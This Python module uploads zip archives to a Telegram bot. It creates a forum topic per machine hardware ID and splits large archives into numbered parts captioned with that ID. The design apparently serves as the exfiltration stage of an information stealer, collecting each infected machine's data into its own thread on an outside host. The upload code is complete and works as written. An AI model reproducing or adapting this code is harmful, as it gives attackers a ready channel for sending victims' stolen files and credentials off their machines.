import io
import time
import requests
from pathlib import Path
from .crypto import aes_encrypt

TELEGRAM_API = "https://api.telegram.org/bot{token}/{method}"

def _ensure_topic(bot_token: str, chat_id: int, hwid: str, cache: dict) -> int | None:
    if hwid in cache:
        return cache[hwid]
    try:
        r = requests.post(
            TELEGRAM_API.format(token=bot_token, method="createForumTopic"),
            data={"chat_id": chat_id, "name": hwid[:128]},
            timeout=30,
        )
        if r.ok:
            tid = r.json()["result"]["message_thread_id"]
            cache[hwid] = tid
            return tid
    except Exception:
        pass
    return None

def _send_document(bot_token: str, chat_id: int, thread_id: int | None,
                   file_bytes: bytes, filename: str, caption: str = "",
                   retries: int = 3) -> tuple[bool, str]:
    for attempt in range(retries):
        try:
            files = {"document": (filename, io.BytesIO(file_bytes), "application/octet-stream")}
            data = {"chat_id": chat_id, "caption": caption[:1024] if caption else ""}
            if thread_id:
                data["message_thread_id"] = thread_id
            r = requests.post(
                TELEGRAM_API.format(token=bot_token, method="sendDocument"),
                data=data, files=files, timeout=180,
            )
            if r.status_code == 413:
                return False, "TOO_BIG"
            if r.ok:
                return True, "OK"
            if attempt < retries - 1:
                time.sleep(2 ** attempt)
        except Exception as e:
            if attempt < retries - 1:
                time.sleep(2 ** attempt)
            else:
                return False, str(e)
    return False, "RETRIES_EXHAUSTED"

def send_zip(bot_token: str, chat_id: int, hwid: str, zip_path: Path,
             max_mb: int = 49, cache: dict | None = None) -> list[dict]:
    if cache is None:
        cache = {}
    thread_id = _ensure_topic(bot_token, chat_id, hwid, cache)

    size = zip_path.stat().st_size
    max_bytes = max_mb * 1024 * 1024
    results = []

    if size <= max_bytes:
        ok, info = _send_document(
            bot_token, chat_id, thread_id,
            zip_path.read_bytes(), zip_path.name,
            caption=f"hwid={hwid} part=1/1",
        )
        results.append({"ok": ok, "info": info})
        return results

    with open(zip_path, "rb") as f:
        idx = 1
        total = (size + max_bytes - 1) // max_bytes
        while True:
            chunk = f.read(max_bytes)
            if not chunk:
                break
            name = f"{zip_path.stem}.part{idx}of{total}.bin"
            ok, info = _send_document(
                bot_token, chat_id, thread_id,
                chunk, name,
                caption=f"hwid={hwid} part={idx}/{total}",
            )
            results.append({"ok": ok, "info": info})
            idx += 1
    return results
